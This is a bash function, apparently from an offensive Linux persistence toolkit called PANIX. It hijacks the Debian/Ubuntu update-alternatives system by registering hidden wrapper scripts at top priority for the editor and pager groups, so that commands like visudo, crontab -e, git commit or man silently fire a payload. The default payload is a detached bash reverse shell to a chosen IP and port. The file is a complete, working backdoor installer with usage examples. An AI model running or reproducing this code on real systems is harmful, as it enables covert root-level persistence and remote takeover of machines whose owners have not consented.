setup_alternatives() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_group=""

	# Alternatives (update-alternatives) persistence.
	#
	# Abuses the Debian/Ubuntu alternatives system to register a malicious
	# wrapper script with a high priority for common alternative groups
	# (editor, pager, vi, view, etc.). When any program invokes the
	# alternative (e.g. visudo → editor, man → pager), the wrapper
	# fires the payload and then exec's the original binary transparently.
	#
	# Root only: update-alternatives requires root.
	#
	# Triggers include:
	#   - editor:  visudo, crontab -e, git commit, systemctl edit
	#   - pager:   sensible-pager, pager <file>
	#
	# To test: sudo visudo (for editor), or man ls (for pager)
	#
	# Ref: man update-alternatives

	usage_alternatives() {
		echo "Usage: ./panix.sh --alternatives [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --target <group>                   Target alternative group (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --target <group>                   Target alternative group (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--target )
				shift
				target_group="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --alternatives --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (specific group):"
				echo "sudo ./panix.sh --alternatives --default --ip 10.10.10.10 --port 1337 --target editor"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --alternatives --custom --payload '/tmp/backdoor.sh' --target pager"
				exit 0
				;;
			--help|-h )
				usage_alternatives
				exit 0
				;;
			* )
				echo "Invalid option for --alternatives: $1"
				echo "Try './panix.sh --alternatives --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "update-alternatives requires root."
		exit 1
	fi

	# Check update-alternatives is available
	if ! command -v update-alternatives &>/dev/null; then
		echo "Error: update-alternatives is not installed or not in PATH."
		echo "This technique requires a Debian/Ubuntu-based system (or one with the alternatives system)."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --alternatives --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine which alternative groups to target
	# ================================================================
	# Each group needs:
	#   - The group name (e.g. "editor")
	#   - The symlink path (e.g. /usr/bin/editor)
	#   - The original binary that the alternative currently points to

	local groups_to_target=()

	if [[ -n "$target_group" ]]; then
		groups_to_target=("$target_group")
	else
		# Auto-detect: target all registered groups that exist
		local candidates=("editor" "pager")
		for candidate in "${candidates[@]}"; do
			if update-alternatives --display "$candidate" &>/dev/null; then
				groups_to_target+=("$candidate")
			fi
		done

		if [[ ${#groups_to_target[@]} -eq 0 ]]; then
			echo "[-] Error: No suitable alternative groups found."
			echo "    Specify one with --target <group>."
			exit 1
		fi
	fi

	# ================================================================
	# Deploy wrapper scripts for each target group
	# ================================================================

	local deployed=0
	local wrapper_dir="/usr/local/lib/.panix"
	mkdir -p "$wrapper_dir"

	for group in "${groups_to_target[@]}"; do
		echo ""
		echo "[*] Processing alternative group: $group"

		# Get the symlink path for this group.
		# "update-alternatives --display editor" outputs a line like:
		#   link editor is /usr/bin/editor
		local link_path
		link_path=$(update-alternatives --display "$group" 2>/dev/null | grep "^  link $group is " | awk '{print $NF}')

		if [[ -z "$link_path" ]]; then
			# Fallback: common symlink paths
			case "$group" in
				editor) link_path="/usr/bin/editor" ;;
				pager)  link_path="/usr/bin/pager" ;;
				*)      link_path="/usr/bin/$group" ;;
			esac
			echo "[*] Using fallback link path: $link_path"
		fi

		# Resolve the current "best" alternative (the actual binary)
		local original_binary
		original_binary=$(update-alternatives --display "$group" 2>/dev/null | grep "link currently points to" | awk '{print $NF}')

		if [[ -z "$original_binary" ]]; then
			# Fallback: resolve the symlink
			original_binary=$(readlink -f "$link_path" 2>/dev/null)
		fi

		if [[ -z "$original_binary" || ! -f "$original_binary" ]]; then
			echo "[-] Warning: Could not determine the current binary for '$group'. Skipping."
			continue
		fi

		echo "[*] Current $group binary: $original_binary"

		local wrapper_script="${wrapper_dir}/.panix-${group}"

		# Create the wrapper script:
		# 1. Fire the payload (backgrounded, detached)
		# 2. exec the original binary with all args (transparent to the caller)
		cat > "$wrapper_script" <<-WRAPPER
		#!/bin/sh
		# PANIX
		${payload}
		exec ${original_binary} "\$@"
		WRAPPER
		chmod +x "$wrapper_script"
		echo "[+] Created wrapper script: $wrapper_script"

		# Register with update-alternatives at priority 999 (highest)
		echo "[*] Running: update-alternatives --install $link_path $group $wrapper_script 999"
		local install_output
		install_output=$(update-alternatives --install "$link_path" "$group" "$wrapper_script" 999 2>&1)
		if [[ $? -ne 0 ]]; then
			echo "[-] Error: Failed to register alternative for '$group'."
			echo "    $install_output"
			rm -f "$wrapper_script"
			continue
		fi

		# Force-set our wrapper as the active alternative
		update-alternatives --set "$group" "$wrapper_script" 2>/dev/null
		echo "[+] Registered and activated alternative: $group -> $wrapper_script (priority 999)"

		deployed=$((deployed + 1))
	done

	if [[ $deployed -eq 0 ]]; then
		echo ""
		echo "[-] Error: No alternatives were deployed."
		exit 1
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Alternatives persistence established!"
	echo "[*] Deployed $deployed alternative group(s): ${groups_to_target[*]}"
	echo "[*] Wrapper scripts stored in: $wrapper_dir"
	echo "[*] Payload fires when any program invokes the hijacked alternative."
	echo "[*] Triggers:"
	for group in "${groups_to_target[@]}"; do
		case "$group" in
			editor) echo "    - editor: visudo, crontab -e, git commit, systemctl edit, select-editor" ;;
			pager)  echo "    - pager:  sensible-pager, pager <file>" ;;
			*)      echo "    - $group: any program that calls /usr/bin/$group" ;;
		esac
	done
	echo "[*] To verify: update-alternatives --display <group>"
}
